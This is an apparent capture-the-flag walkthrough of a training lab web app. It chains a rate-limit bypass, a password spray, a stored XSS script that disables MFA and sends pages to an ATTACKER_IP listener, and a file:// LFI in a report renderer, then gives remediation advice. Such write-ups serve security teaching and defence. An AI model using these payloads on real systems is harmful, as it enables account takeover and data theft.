# HackSmarter: Embedded — Walkthrough

**Difficulty:** Medium
**Category:** Web Application Exploitation → Authenticated RCE-adjacent (LFI)
**Target:** `10.1.74.208`
**Date:** December 2026

> Chained a leaked credential, a rate-limit bypass, a stored XSS against an internal bot, and a server-side LFI/SSRF to go from zero knowledge to full compromise of the admin account and local file read.

---

## TL;DR — Attack Chain

```
Password spray (rate-limit bypass via X-Forwarded-For)
        │
        ▼
Valid creds for "tommy" → blocked by MFA
        │
        ▼
Stored XSS in /messages → fires inside tommy's authenticated bot session
        │
        ▼
XSS payload calls /api/mfa/disable → tommy's MFA stripped
        │
        ▼
Login as tommy (no MFA) → admin-only /dashboard/report unlocked
        │
        ▼
LFI/SSRF in report image renderer (file:// scheme) → read /home/tommy/flag.txt
        │
        ▼
FLAG: HSM{3xpL0iT_Ch41n_M4st3R}
```

---

## 1. Reconnaissance

### Port scan

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | ssh | OpenSSH 9.6p1 (Ubuntu) — publickey only |
| 2222/tcp | ssh | OpenSSH 10.0p2 (Debian) — publickey only |
| 8080/tcp | http | Gunicorn / Flask app "HackSmarter Cloud" |

Both SSH services were public-key only, closing off credential-based SSH access. The web app on 8080 was the viable entry point.

### Content discovery

A full-depth fuzz of the Flask app surfaced the following routes:

```
/login
/logout
/dashboard
/messages
/messages/send
/messages/view/<id>
/messages/delete/<id>
/update_profile
/mfa
/mfa/setup
/api/mfa/disable      <- only visible when MFA is enabled on the account
/dashboard/report     <- only visible for user "tommy"
/static
```

Two routes were **conditionally rendered** based on account state, which was the first hint that privilege/role logic was being enforced client-side as much as server-side.

### Rate limiting

Login attempts were capped at 3 requests/minute, keyed on the `X-Forwarded-For` header rather than the real peer address.

**Bypass:** rotate `X-Forwarded-For` on every request to reset the counter, enabling unlimited-speed credential spraying.

---

## 2. Foothold — Credential Spray

A provisioned low-privilege account was available for testing: `brian:HackSmarter123!` (user_id 1).

Spraying a supplied username list against a leaked password (`cJ2yxWMs3XEHbO`), using the rate-limit bypass above:

```
[+] SUCCESS  tommy -> 302 /mfa
```

`tommy:cJ2yxWMs3XEHbO` (user_id 2) was valid, but the login flow redirected to `/mfa` with a partial, pre-authenticated session (`{"pre_mfa_user_id": 2}`). Tommy's account also turned out to be the one with access to the admin-only reporting feature — so bypassing his MFA became the critical path.

---

## 3. MFA Bypass — Stored XSS Against an Internal Bot

Message bodies in `/messages` accepted raw, unescaped HTML. Sending a benign `<img>` tag confirmed that an internal bot account periodically logs in as **tommy** and renders received messages:

```
10.1.74.208 - - "GET /xb-tommy HTTP/1.1" 404
```

With a confirmed render-as-tommy primitive, the next step was to use it to strip tommy's MFA and exfiltrate his authenticated pages:

```html
<script>
(async()=>{
 const send=(u,d)=>fetch('http://ATTACKER_IP:8000/x?u='+encodeURIComponent(u),
                          {method:'POST',mode:'no-cors',body:d});
 try{
   await fetch('/api/mfa/disable',{method:'POST'});
   await send('disable','done');
 }catch(e){}
 for (const p of ['/dashboard','/messages','/mfa/setup']){
   try{
     const r = await fetch(p);
     const t = await r.text();
     await send(p,t);
   }catch(e){}
 }
})();
</script>
```

When the bot rendered the message as tommy, this:
1. Called `/api/mfa/disable` using tommy's live session — disabling his MFA.
2. Exfiltrated `/dashboard`, `/messages`, and `/mfa/setup` to an attacker-controlled listener for reconnaissance.

With MFA removed, logging in with `tommy:cJ2yxWMs3XEHbO` went straight to `/dashboard` — no second factor required. Tommy's dashboard exposed an admin-only control: `/dashboard/report`.

---

## 4. Privilege Escalation — SSRF/LFI in the Report Generator

`/dashboard/report` accepts a `report_html` parameter and post-processes it: every `src="..."` attribute is fetched **server-side** via `urllib.request.urlopen()` (5s timeout) and re-embedded as a base64 data URI — intended for inlining remote images into a PDF/HTML report.

The fetcher placed no restriction on URL scheme, accepting both `http://` (SSRF into the internal network) and **`file://`** (local arbitrary file read).

### Proof — reading `/etc/passwd`

```
POST /dashboard/report
report_html=<img src="file:///etc/passwd">

→ <img src="data:image/jpeg;base64,cm9vdDp4OjA6MDpyb290Oi9yb290Oi8vYmluL2Jhc2g...">
```

### Root cause (recovered via the LFI itself, `/app/app.py`)

```python
# Access control check happens here...
if user['username'] != 'tommy':
    flash('Only administrators can generate reports.', 'error')

# ...but the fetcher below has no scheme allow-list.
def replace_img_src(match):
    src = match.group(1)
    req = urllib.request.Request(src)
    with urllib.request.urlopen(req, timeout=5) as response:
        content = response.read()
        return f'src="data:image/jpeg;base64,{base64.b64encode(content).decode()}"'

processed_html = re.sub(r'src=["\'](.*?)["\']', replace_img_src,
                         html_content, flags=re.IGNORECASE)
```

The authorization check correctly gates *who* can reach the endpoint, but the endpoint itself trusts the `src` value completely — a classic case of access control and input validation being handled as two unrelated problems.

---

## 5. Flag

```
POST /dashboard/report
report_html=<img src="file:///home/tommy/flag.txt">
```

Decoding the returned base64 data URI:

```
HSM{3xpL0iT_Ch41n_M4st3R}
```

---

## 6. Supporting Findings

| # | Finding | Impact | Severity |
|---|---------|--------|----------|
| 1 | Hard-coded Flask `secret_key` (`'super_secret_session_key'`) | Forge arbitrary sessions with no credentials at all — confirmed with `flask-unsign --sign --cookie '{"user_id":2}'`, landing directly on tommy's admin dashboard with no MFA or XSS needed | Critical |
| 2 | TOTP secrets stored in cleartext; tommy's was the well-known test seed `JBSWY3DPEHPK3PXP` | Second factor is predictable/clonable even without the XSS path | High |
| 3 | Stored XSS in message bodies, rendered by an authenticated internal bot | Full account takeover of any user the bot renders as (here, the admin) | High |
| 4 | Rate limiter keyed on client-supplied `X-Forwarded-For` | Unlimited-speed credential spraying | Medium |
| 5 | Username changes have no uniqueness check | Inbox/identity collision and takeover | Medium |
| 6 | LFI/SSRF in the report image renderer (`file://`, `http://` both honored) | Arbitrary local file read; pivot point into internal network | Critical |

---

## 7. Remediation

- **Report renderer:** Drop server-side URL fetching for user-supplied `src` values entirely, or allow-list `https://` only; explicitly reject `file://`, `gopher://`, and other non-HTTP schemes; block redirects and RFC1918/loopback ranges to close the SSRF path.
- **Session secret:** Load `SECRET_KEY` from a high-entropy value in the environment/secret manager, never hard-code it, and rotate on any suspected leak.
- **MFA secrets:** Encrypt TOTP seeds at rest; never ship a shared/default seed to any account.
- **Input handling:** Sanitize or escape all user-supplied HTML in rendered messages (allow-list sanitizer, not raw interpolation).
- **Identity:** Enforce username uniqueness at the database layer (unique constraint), not just in application logic.
- **Rate limiting:** Key limits on the real client IP, using a trusted-proxy allow-list, rather than a spoofable client-supplied header.

---

## 8. Lessons / Takeaways

- Authorization checks and input validation are separate controls — gating *who* can call an endpoint says nothing about whether the endpoint itself is safe to call. The LFI here lived entirely inside a feature that was otherwise "properly" access-controlled.
- An authenticated bot that renders user-controlled content is a privilege escalation primitive, not just an XSS footnote — it's worth explicitly hunting for any "reviewed by staff" / "rendered by bot" workflow early in recon.
- Header-based rate limiting (`X-Forwarded-For`, `X-Real-IP`, etc.) is only as strong as the trust boundary around it; if the app trusts a client-controlled header, the control doesn't really exist.

---

*Writeup for a training/lab environment (HackSmarter platform). All IPs, usernames, and the flag correspond to an isolated exercise instance.*
